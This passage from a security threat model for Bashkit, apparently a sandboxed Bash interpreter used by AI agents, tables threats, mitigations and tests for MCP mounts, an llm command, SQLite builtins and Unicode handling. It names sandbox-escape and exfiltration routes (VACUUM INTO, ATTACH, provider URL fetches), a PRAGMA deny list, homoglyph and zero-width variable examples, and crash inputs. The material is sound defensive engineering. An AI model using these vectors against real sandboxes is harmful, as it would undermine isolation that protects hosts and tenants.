| TM-MCP-002 | Catalog or cache exhaustion | High | Per mount `McpLimits`: 50,000 nodes and 16 MiB catalog bytes (listings, generated scripts, search snapshot), 256 entries / 4 MiB resource cache per server; reads also charged to `ReadCharge`; HTTP bodies capped by `HttpLimits`. Lower than mcpfs defaults because tenants share a process | `catalog_limits_fail_closed`, `mcpfs::catalog_budget::tests::*` |
| TM-MCP-003 | Oversized tool arguments | Medium | 8 MiB cap on encoded arguments (mcpfs), checked before the request | `tool_arguments_are_capped_at_8_mib` |
| TM-MCP-004 | Slow or stuck server holds the tenant | Medium | Tool calls time out at min(`McpLimits::tool_timeout`, remaining `exec` deadline) and resource reads at `McpLimits::resource_timeout` (5 s each by default; HTTP at most 600 s), always cut by the `exec` timeout; a timed-out HTTP request is cancelled on the server with `notifications/cancelled` (1 s, best effort); discovery at 120 s and always by the `exec` timeout; all I/O is async on the caller's task | `a_stuck_server_is_cut_off_by_the_exec_deadline`, `a_stuck_tool_call_times_out`, `request_timeouts_are_configurable`, `a_timed_out_call_is_cancelled_on_the_server` |
| TM-MCP-005 | Credential leakage into the sandbox | High | HTTP servers authenticate through credential injection below the sandbox; no token in VFS, env, argv, scripts or errors. Host clients hold their own credentials | `credentials_are_injected_outside_the_sandbox`, `missing_credentials_surface_as_an_error` |
| TM-MCP-006 | Cross-tenant leakage of sessions, catalogs or caches | High | Mounts, registry, sessions and caches belong to one `Bash`; nothing MCP-related is process-wide | `instances_do_not_share_mounts_or_sessions` |
| TM-MCP-007 | Server-driven actions (sampling, roots, elicitation) | Medium | Client advertises no capabilities; server requests on the response stream are ignored | `initialize_advertises_no_client_capabilities` |
| TM-MCP-008 | Egress bypass via server URL | High | Streamable HTTP uses the instance `HttpClient`: allowlist, SSRF precheck, hooks; no network without an allowlist. The CLI lifts the private-address block only when every `--mcp` server is on loopback | `the_network_allowlist_applies`, `a_local_mcp_server_is_reachable_alone`, `mcp_loopback_urls_are_recognized` |
| TM-MCP-009 | Writes into the mount | Low | Every mutation returns `Read-only file system` | `mount_is_read_only` |
| TM-MCP-010 | `mcpfs invoke` on arbitrary paths | Medium | Resolves the path through this instance's mounts and requires a tool node; anything else fails with exit 1 and no output | `invoke_rejects_paths_that_are_not_tools`, `only_mounted_event_scripts_subscribe` |
| TM-MCP-011 | A subscription passes a host's gate for tool calls | Medium | `before_mcp_call` fires for `subscribe` with tool `events/<type>`; it can cancel or rewrite before anything reaches the server. Only `subscribe` subscribes: reading, `--help` and `search` send nothing | `the_call_hook_gates_and_rewrites_subscriptions`, `nothing_subscribes_but_the_command` |
| TM-MCP-012 | An event payload passes for a control line, or adds lines | Medium | One JSON line per event, control characters escaped; a top-level `type` and `cursor` of the event are removed or overwritten, so only the command's own lines have a `type` | `event_data_cannot_forge_lines`, `a_hostile_descriptor_cannot_inject_code` |
| TM-MCP-013 | An endless stream, event, cursor or reconnect loop exhausts the tenant | High | One notification is held at a time, so the server waits for the script; a Python `stream` callable has at most 32 threads for each client; one event is at most `HttpLimits::max_response_bytes`, a cursor 64 KiB, remembered ids 4,096; intervals are 1 s to 1 h; every round is charged to the execution budget; the `exec` deadline ends all | `an_oversized_event_ends_the_stream`, `a_flood_ends_at_the_limits`, `a_server_that_is_gone_is_given_up`, `a_server_cannot_choose_extreme_intervals` |
| TM-MCP-014 | Arguments or server-chosen names inject HTTP headers (`x-mcp-header`) | High | Header names are `Mcp-Param-` plus token characters; values with other than printable ASCII are sent as Base64; an entry with an invalid mark is dropped | `arguments_cannot_inject_headers`, `mcpfs::routing::tests` |

Prompt injection in descriptions, help text or results is out of scope here:
it is data for the model, as with any tool output. A timed-out tool call may
still have run on the server (same as mcpfs).

---

## llm Command Security (TM-LLM)

> **Opt-in.** Only a host that depends on `contrib/llm` and registers the
> command has it. Scripts are untrusted, model replies are untrusted, and each
> call costs the host money. See [llm Command](../integrations/llm-command.md).

### Threats

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-LLM-001 | API keys or internal host names reach the script | High | The host makes the providers; no key option, file or variable exists. Only the text of a rejected request is shown, scrubbed and cut to 500 characters; other failures have a fixed text. The full error goes to `on_call` | `provider_errors_do_not_leak`, `host_configuration_is_checked` |
| TM-LLM-002 | A script without network access sends data to a server of its choice by having the provider fetch a URL | High | Attachments and fragments given as URLs are refused, also from templates and the log; content is always sent inline | `urls_are_refused`, `a_forged_log_cannot_name_files` |
| TM-LLM-003 | Unbounded spending or memory | High | `LlmLimits`: calls and tokens in total, output tokens, input bytes, reply bytes and time of each call; the counts are atomic across parallel jobs and shared by clones; expanded templates, attachments named in the log and indented JSON are bounded while they are built | `limits`, `stored_attachments_count_as_input`, `placeholders_follow_python_string_template`, `indented_json_is_bounded`, `a_reader_that_leaves_ends_the_call` |
| TM-LLM-004 | A script uses a model that the host did not approve | Medium | `allow_models` is checked on the resolved provider and id, so aliases, `LLM_MODEL`, templates, the log and files that the script writes itself are covered | `allowed_models_bind_every_way_to_name_one` |
| TM-LLM-005 | Crafted files under the user directory (names, aliases, templates, log) reach other paths or crash the command | Medium | Template names and attachment ids are checked before they become paths; files are parsed as data with limits, and damage is an error or skipped; all paths are in the VFS | `a_forged_log_cannot_name_files`, `a_damaged_or_unwritable_log_is_reported`, `templates` |

Accepted: a prompt leaves the shell for the provider whatever the network
allowlist says, since that is what the command is for. Text in a reply can be
prompt injection for whoever reads it. The token total is checked before a call,
so parallel calls and the last one can pass it.

---

## SQLite Security (TM-SQL)

> **Experimental and opt-in for now.** The `sqlite`/`sqlite3` builtins embed
> Turso's pure-Rust SQLite-compatible engine. Library callers must compile
> the `sqlite` feature, register the builtin with `.sqlite()` or
> `.sqlite_with_limits(...)`, and set `BASHKIT_ALLOW_INPROCESS_SQLITE=1`
> before SQL executes. Without the runtime opt-in, registered commands fail
> closed with a disabled error.

Bashkit runs SQLite in-process against databases stored in the virtual
filesystem or `:memory:`. The default backend loads and flushes whole database
files through the VFS; the VFS backend implements Turso's `IO` trait over
`Arc<dyn FileSystem>`. Neither backend intentionally touches the host
filesystem.

### Threats

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-SQL-001 | Code execution via BETA upstream | Critical | Cargo feature + builder registration + runtime opt-in gate | `tm_sql_001_default_disabled_without_opt_in` |
| TM-SQL-002 | Sandbox escape via host filesystem | Critical | DB files, `.read`, and VFS backend paths resolve through `Arc<dyn FileSystem>` | `tm_sql_002_paths_resolve_only_to_vfs`, `tm_sql_002b_vfs_backend_isolated_to_bash_fs` |
| TM-SQL-003 | DoS via large SQL input | High | `SqliteLimits::max_script_bytes` | `tm_sql_003_oversize_script_rejected` |
| TM-SQL-004 | DoS via huge result set | High | `SqliteLimits::max_rows_per_query`, enforced before materialising each row | `tm_sql_004_oversize_result_set_aborts` |
| TM-SQL-005 | DoS via huge DB file | High | `SqliteLimits::max_db_bytes` on load and while growing DBs on both backends | `tm_sql_005_oversize_db_file_rejected`, `db_growth_beyond_max_rejected_on_both_backends` |
| TM-SQL-005a | DoS via wall-clock burn | High | Per-step deadline and `Statement::interrupt()` | `deadline_already_expired_aborts_with_timeout` |
| TM-SQL-005b | DoS via statement flood | Medium | `SqliteLimits::max_statements` after splitting | `too_many_statements_rejected` |
| TM-SQL-006 | Binary truncation in BLOB round-trip | Medium | Values backed by `Vec<u8>` | `tm_sql_006_null_bytes_in_text_safely_round_trip` |
| TM-SQL-007 | CSV escape failure with separator-bearing blobs | Medium | RFC-4180 quoting | `tm_sql_007_blob_with_separator_quoted_in_csv` |
| TM-SQL-008 | Stack overflow via recursive `.read` | High | `MAX_DOT_READ_DEPTH` hard cap | `tm_sql_008_recursive_dot_read_eventually_terminates` |
| TM-SQL-009 | Cross-database access via `ATTACH`/`DETACH` | High | Case/comment-aware policy rejection | `tm_sql_009_attach_detach_rejected`, `attach_blocked_even_with_leading_comment` |
| TM-SQL-010 | DoS or fingerprinting via dangerous PRAGMAs | High | `SqliteLimits::pragma_deny` default deny list; policy parser handles comments plus quoted/schema-qualified names | `tm_sql_010_pragma_deny_blocks_resource_knobs`, `pragma_schema_qualified_match` |
| TM-SQL-011 | Host-side error string disclosure | Medium | `sanitize()` strips host path annotations from Turso errors | Manual exploratory review |
| TM-SQL-012 | Sandbox escape via `VACUUM INTO` writing host files | High | Policy rejects `VACUUM`, with or without `INTO` | `vacuum_into_blocked`, `vacuum_plain_blocked`, `vacuum_blocked_with_leading_comment` |
| TM-SQL-013 | DoS via cumulative `.dump` output | High | `bounded_append()` applies `max_output_bytes` after each schema or row chunk | `dump_respects_output_cap`, `dump_output_cap_enforced_across_multiple_tables` |
| TM-SQL-014 | DoS via work performed inside a single `Statement::step()` (recursive CTE feeding an aggregate, filtered cross join) | High | turso progress handler consulted every 1024 VM instructions charges the `ExecutionBudget` and interrupts on deadline/budget breach | `unbounded_recursive_cte_hits_deadline`, `rowless_cross_join_hits_deadline`, `unbounded_recursive_cte_consumes_shared_work_budget` |

### Test Shape

SQLite coverage intentionally mixes black-box and white-box checks:

- **Black-box**: `tests/integration/sqlite_integration_tests.rs` and
  `tests/integration/sqlite_security_tests.rs` drive `Bash::exec`, shell parsing,
  redirection, pipelines, the `sqlite3` alias, opt-in failure, VFS
  persistence, and policy errors through the public API.
- **White-box**: `builtins/sqlite/tests.rs` exercises parser splitting,
  SQL policy sniffing, sanitizer behavior, backend equivalence, formatter
  modes, resource limits, and dot-command recursion directly inside the
  module.
- **Differential/fuzz**: `tests/integration/sqlite_differential_tests.rs`,
  `tests/integration/sqlite_compat_tests.rs`, and `tests/integration/sqlite_fuzz_tests.rs` compare
  against host `sqlite3` where available and assert no-panic/no-leak
  invariants for generated inputs.

Exploratory probing found and fixed two gaps in this section: quoted
schema-qualified PRAGMAs such as `PRAGMA main."cache_size"` bypassed the deny
list, and the VFS backend used the default 256 MiB cap instead of the caller's
custom `max_db_bytes` while allowing growth past the cap.

---

## Unicode Security (TM-UNI)

Unicode handling presents a broad attack surface in any interpreter that processes
untrusted text input. Bashkit processes Unicode in script source, variable values,
filenames, and builtin arguments (awk/sed/grep patterns). This section catalogs
Unicode-specific threats beyond the path-level protections in TM-DOS-015.

**Context**: AI agents (Bashkit's primary users) frequently generate Unicode content,
LLMs produce box-drawing characters, emoji, CJK, accented text, and other multi-byte
sequences in comments, strings, and data. Issue #395 demonstrated that the awk parser
panics on multi-byte Unicode because it conflates character positions with byte offsets.

### 11.1 Builtin Parser Byte-Boundary Safety

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-001 | Byte-boundary panic in awk | `awk '{print}' <<< "─ comment"`, multi-byte char causes `self.input[self.pos..]` panic; also `awk '-¸'`, where the short-option split used byte index 2 | `catch_unwind` (TM-INT-001) catches the panic. The program parser is char-based and seeded in `unicode_security_tests::byte_boundary_safety`; the option parser now splits one whole character past the dash (`char_indices().nth(2)`) and is seeded in `awk_fuzz_scaffold_tests` (`awk_fuzz` crash `a10f82c7`) | **FIXED** |
| TM-UNI-002 | Byte-boundary panic in sed | `sed 's/─/x/' file`, similar byte-offset slicing | The sed script parser is char-based end to end, so a multi-byte delimiter is parsed rather than sliced (issue #2427) | **FIXED** |
| TM-UNI-015 | Byte-boundary panic in expr | `expr substr "café" 4 1`, char position used as byte index in string slice | `length` and `substr` count and slice characters (issue #434); `catch_unwind` stays as a backstop | **FIXED** |
| TM-UNI-016 | Byte-boundary panic in printf | `printf "%.1s" "é"`, precision truncation slices mid-character | No string slicing: `%s` precision truncates output bytes, as Bash 5.2 does, and `%b`/`%q` truncate by characters (issue #435) | **FIXED** |
| TM-UNI-017 | Byte-level char set in cut/tr | `echo "café" \| tr 'é' 'x'`, `as_bytes()` iteration drops multi-byte chars | Char sets, delimiters and `-c` ranges iterate characters (issue #436) | **FIXED** |
| TM-UNI-018 | Byte/char confusion in arithmetic | `((α=1))`, `find('=')` byte offset used as char index in `.chars().nth()` | Byte-safe indexing for compound-assignment detection (issue #437, PR #474) | **FIXED** |
| TM-UNI-019 | Byte/char confusion in URL matching | Allowlist path with multi-byte chars, `pattern_path.len()` bytes used as char index | Path boundary check uses byte offsets throughout (issue #438, PR #475) | **FIXED** |
| TM-UNI-020 | Byte-boundary panic in tomlq | `printf '%s\n' "k='\u{f8ff}' #c" \| tomlq k`: `strip_inline_comment` enumerated `s.chars()` and used that *char* index to slice `s` by bytes, so any multi-byte character before the `#` sliced inside it | `char_indices()` supplies the byte offset the slice needs, which also drops a `Vec<char>` allocation. Seeded in `tomlq_fuzz_scaffold_tests` and unit-tested on `strip_inline_comment`; found by `tomlq_fuzz` in both plan modes | **FIXED** |

**TM-UNI-020** (fixed): the third site of this class in as many days, after awk's program
parser and its option split. The shape is always the same -- an index produced by walking
`chars()` is spent on a byte slice -- and it is invisible in ASCII testing, so only a
multi-byte input reaches it. `tomlq`'s `strip_inline_comment` collected a `Vec<char>`,
enumerated it, and returned `s[..i]` on the first `#`; `catch_unwind` turned the panic into
`tomlq: builtin failed unexpectedly`, which is itself a `UNIVERSAL_BANNED` shape, so
`tomlq_fuzz` reported it as a leak in both plan modes. The fix is `char_indices()`, which hands
back the byte offset the slice actually wants. A sweep of the remaining `chars()`-derived
indices in `crates/bashkit/src` found no further sites: the other candidates slice on
`content.len()` and `str::find`, both already byte offsets. The general rule for new code:
never spend a `chars().enumerate()` index on a slice; take the offset from `char_indices()`.

**Current Risk**: LOW. Every byte-boundary site in this section is fixed (issues #395,
#434-#438, #2427 and TM-UNI-020); `catch_unwind` (TM-INT-001) stays as a backstop, and
`fuzz_exec` treats a caught panic as a failure, so a regression surfaces in fuzzing rather
than as a silent "builtin failed unexpectedly". Status rows still describe the original
attack vector and root cause for reference.

**Root Cause**: A pervasive pattern across multiple components: code uses `.find()`,
`.len()`, or manual counters that return **byte offsets** but then passes these values
to APIs expecting **character indices** (`.chars().nth()`) or uses them where char-based
counting is needed. For ASCII this is coincidentally correct. For multi-byte UTF-8 (2–4
bytes per char), character position N does not equal byte offset N.

**Safe Patterns**: Use one of:
1. `char_indices()` iteration, returns `(byte_offset, char)` pairs
2. `is_char_boundary()` checks before slicing
3. Consistent byte-only offsets from `.find()` for slicing

The `logging_impl.rs:truncate()` function demonstrates the correct pattern using
`is_char_boundary()`.

### 11.2 Zero-Width Character Injection

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-003 | Zero-width chars in filenames | `touch "/tmp/file\u{200B}name"`, invisible ZWSP creates confusable filenames | `find_unsafe_path_char()` rejects U+200B-U+200D, U+2060, U+FEFF, U+180E in path components | **MITIGATED** |
| TM-UNI-004 | Zero-width chars in variable names | `\u{200B}PATH=malicious`, invisible char makes variable look like PATH | Not detected; Bash itself allows this | **ACCEPTED** |
| TM-UNI-005 | Zero-width chars in script source | `echo "pass\u{200B}word"`, invisible char in string literal | Not detected; pass-through is correct Bash behavior | **ACCEPTED** |

**Current Risk**: LOW for filenames (path validation gap), MINIMAL for variables/scripts
(correct pass-through behavior matches Bash)

**Status**: TM-UNI-003 is **MITIGATED**. `find_unsafe_path_char()` (`crates/bashkit/src/fs/limits.rs`)
rejects the zero-width set U+200B (ZWSP), U+200C (ZWNJ), U+200D (ZWJ), U+2060 (Word Joiner),
U+FEFF (BOM/ZWNBSP), U+180E (Mongolian Vowel Separator) in path components. Variable names and
script content still pass through as-is to match Bash behavior (TM-UNI-004, TM-UNI-005).

### 11.3 Homoglyph / Confusable Characters

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-006 | Homoglyph filename confusion | `/tmp/tеst.sh` (Cyrillic е U+0435 vs Latin e U+0065), visually identical filenames with different content | Not detected; full homoglyph detection is impractical | **ACCEPTED** |
| TM-UNI-007 | Homoglyph variable confusion | `pаth=/evil` (Cyrillic а) vs `path=/safe` (Latin a) | Not detected; matches Bash behavior | **ACCEPTED** |

**Current Risk**: LOW, Bashkit runs untrusted scripts in isolation. Homoglyph confusion
primarily threatens humans reading code, not automated execution. Full Unicode confusable
detection (UTS #39) would require large lookup tables and produce false positives on
legitimate CJK/accented text.

**Decision**: Accept risk. Document that callers displaying filenames or variable names
to users should apply their own confusable-character detection if needed.

### 11.4 Unicode Normalization

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-008 | Normalization-based filename bypass | NFC "café" vs NFD "café" (composed é vs e+combining acute) create two distinct files with the same visual name | No normalization applied; matches real filesystem behavior | **ACCEPTED** |

**Current Risk**: LOW, This matches POSIX/Linux filesystem behavior (filenames are opaque
byte sequences). macOS normalizes to NFD, Linux does not. Bashkit's VFS treats filenames
as byte-exact strings, consistent with Linux behavior.

**Decision**: Accept risk. Normalization would break round-trip fidelity and is not done by
real Bash on Linux.

### 11.5 Combining Character Abuse

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-009 | Excessive combining marks | Filename with 1000 combining diacritical marks on one base char, visual DoS / potential rendering hang | `max_filename_length` (255 bytes) limits total size | **MITIGATED** |
| TM-UNI-010 | Combining marks in builtin input | `awk` / `grep` pattern with excessive combiners | Execution timeout + builtin parser depth limit | **MITIGATED** |

**Current Risk**: LOW, Existing length limits bound the damage.

### 11.6 Tag Characters and Other Invisibles

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-011 | Tag character hiding | U+E0001-U+E007F (Tags block), invisible chars that can conceal content in filenames | `find_unsafe_path_char()` rejects U+E0000-U+E007F in path components | **MITIGATED** |
| TM-UNI-012 | Interlinear annotation hiding | U+FFF9-U+FFFB (Interlinear Annotations), can hide text in filenames | `find_unsafe_path_char()` rejects U+FFF9-U+FFFB in path components | **MITIGATED** |
| TM-UNI-013 | Deprecated format chars | U+206A-U+206F (Deprecated formatting), can cause display confusion | `find_unsafe_path_char()` rejects U+206A-U+206F in path components | **MITIGATED** |

**Status**: All three are **MITIGATED**. `find_unsafe_path_char()` rejects every documented
invisible/confusable range in path components: zero-width (TM-UNI-003), bidi overrides
U+202A-U+202E / U+2066-U+2069 (TM-DOS-015), deprecated format U+206A-U+206F (TM-UNI-013),
interlinear annotations U+FFF9-U+FFFB (TM-UNI-012), tag block U+E0000-U+E007F (TM-UNI-011).
Variable names, script content, and command output pass through unaffected (matches Bash);
caller-side display sanitization remains useful defense-in-depth.

### 11.7 Bidi in Script Source

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-UNI-014 | Bidi override in script source | [Trojan Source](https://trojansource.codes/), RTL overrides in script comments/strings reorder displayed code, hiding malicious logic | Not detected in script input; paths are protected (TM-DOS-015) | **ACCEPTED** |

**Current Risk**: LOW, Bashkit executes untrusted scripts by design. The Trojan Source
attack targets human code reviewers, not automated execution. Scripts are treated as
untrusted regardless of visual appearance.

**Decision**: Accept risk. Bidi detection in script source would be defense-in-depth for
callers who display scripts to users, but is out of scope for Bashkit's core execution
model. Document as caller responsibility.

### 11.8 Additional Builtin and Component Byte-Boundary Issues

Codebase-wide audit (beyond awk/sed covered in 11.1) found byte/char confusion in
5 additional components. All share the same root cause: using byte offsets where
character indices are expected, or vice versa.

| ID | Component | Attack Vector | Root Cause | Status |
|----|-----------|--------------|------------|--------|
| TM-UNI-015 | `expr` builtin | `expr substr "café" 4 1`, user-provided char positions used as byte indices; `expr length "café"` returns 5 (bytes) not 4 (chars) | `s[start..end]` with char-position args; `.len()` returns bytes | **FIXED** |
| TM-UNI-016 | `printf` builtin | `printf "%.1s" "é"`, precision 1 slices at byte 1, mid-char | `&s[..s.len().min(prec)]` without `is_char_boundary()` | **FIXED** |
| TM-UNI-017 | `cut`/`tr` builtins | `echo "café" \| tr 'é' 'x'`, multi-byte chars in char set specs broken | `as_bytes()` iteration in `expand_char_set()` treats all input as single-byte | **FIXED** |
| TM-UNI-018 | Interpreter arithmetic | `((αβγ=1))`, `find('=')` byte offset passed to `.chars().nth()` | Byte offset from `.find()` used as char index; wrong char inspected | **FIXED** |
| TM-UNI-019 | Network allowlist | `allow("https://example.com/données/")`, byte length as char index | `pattern_path.len()` (bytes) → `url_path.chars().nth(bytes)` | **FIXED** |

**Status**: all five were fixed in March 2026 (issues #434-#438; PRs #474 and #475 for
arithmetic and the allowlist). The Root Cause column records the original bug so new code
can avoid the same pattern.

**Safe Components** (confirmed by audit): lexer (`parser/lexer.rs`, `Chars` iterator +
`ch.len_utf8()` offsets); wc (`.len()`/`.chars().count()` used correctly); grep (regex crate);
jq (jaq crate); sort/uniq (comparison-based, no byte indexing); logging (`logging_impl.rs`,
`is_char_boundary()`); python builtin + Python bindings (PyO3 UTF-8 handling, only ASCII
`find('\n')`); eval harness (`Iterator::find`, `chars().take()`, `from_utf8_lossy()`);
curl/bc/export/date/comm/echo/archive/base64 (`.find()`/slicing only on single-byte ASCII
delimiters); bashkit-scripted-tool (no byte/char patterns).

### Unicode Security Summary

| ID | Threat | Risk | Status | Action |
|----|--------|------|--------|--------|
| TM-UNI-001 | Awk parser byte-boundary panic | MEDIUM | FIXED | Char-based awk parsers (issue #395) |
| TM-UNI-002 | Sed parser byte-boundary panic | MEDIUM | FIXED | Char-based sed script parser (issue #2427) |
| TM-UNI-003 | Zero-width chars in filenames | LOW | MITIGATED | `find_unsafe_path_char()` rejects U+200B-U+200D, U+2060, U+FEFF, U+180E |
| TM-UNI-004 | Zero-width chars in variables | MINIMAL | ACCEPTED | Matches Bash behavior |
| TM-UNI-005 | Zero-width chars in scripts | MINIMAL | ACCEPTED | Correct pass-through |
| TM-UNI-006 | Homoglyph filenames | LOW | ACCEPTED | Impractical to fully detect |
| TM-UNI-007 | Homoglyph variables | LOW | ACCEPTED | Matches Bash behavior |
| TM-UNI-008 | Normalization bypass | LOW | ACCEPTED | Matches Linux FS behavior |
| TM-UNI-009 | Excessive combining marks (filenames) | LOW | MITIGATED | Length limits bound damage |
| TM-UNI-010 | Excessive combining marks (builtins) | LOW | MITIGATED | Timeout + depth limits |
| TM-UNI-011 | Tag character hiding | LOW | MITIGATED | `find_unsafe_path_char()` rejects U+E0000-U+E007F |
| TM-UNI-012 | Interlinear annotation hiding | LOW | MITIGATED | `find_unsafe_path_char()` rejects U+FFF9-U+FFFB |
| TM-UNI-013 | Deprecated format chars | LOW | MITIGATED | `find_unsafe_path_char()` rejects U+206A-U+206F |
| TM-UNI-014 | Bidi in script source | LOW | ACCEPTED | Caller responsibility |
| TM-UNI-015 | Expr substr byte-boundary panic | MEDIUM | FIXED | Char-safe `expr` indexing (issue #434) |
| TM-UNI-016 | Printf precision mid-char panic | MEDIUM | FIXED | No string slicing; `%s` precision counts bytes like Bash (issue #435) |
| TM-UNI-017 | Cut/tr byte-level char set parsing | MEDIUM | FIXED | Char-aware sets and ranges (issue #436) |
| TM-UNI-018 | Interpreter arithmetic byte/char confusion | LOW | FIXED | Byte-safe arithmetic indexing (issue #437) |
| TM-UNI-019 | Network allowlist byte/char confusion | MEDIUM | FIXED | Byte offsets in URL path matching (issue #438) |

### Caller Responsibilities (Unicode)

| Responsibility | Related Threats | Description |
|---------------|-----------------|-------------|
| Sanitize displayed filenames | TM-UNI-003, TM-UNI-006, TM-UNI-011 | Strip zero-width/invisible chars before showing filenames to users |
| Homoglyph detection | TM-UNI-006, TM-UNI-007 | Apply UTS #39 confusable detection if showing script content to users |
| Bidi sanitization | TM-UNI-014 | Strip bidi overrides from script source before displaying to code reviewers |

---

## References

- [Bashkit Architecture](../foundations/architecture.md) - System design
- [Virtual Filesystem](../foundations/vfs.md) - Virtual filesystem design
- [Security Testing](security-testing.md) - Fail-point testing
- [Python Builtin](../runtimes/python-builtin.md) - Python builtin specification
- `src/builtins/system.rs` - Hardcoded system builtins
- `tests/integration/threat_model_tests.rs` - Threat model test suite
- `tests/security_failpoint_tests.rs` - Fail-point security tests
- `tests/integration/unicode_security_tests.rs` - Unicode security tests (TM-UNI-*)
- `tests/integration/security_audit_pocs.rs` - PoC tests for 2026-03 deep audit (TM-INJ-012–016, TM-INF-017–018, TM-DOS-041–050, TM-PY-028)
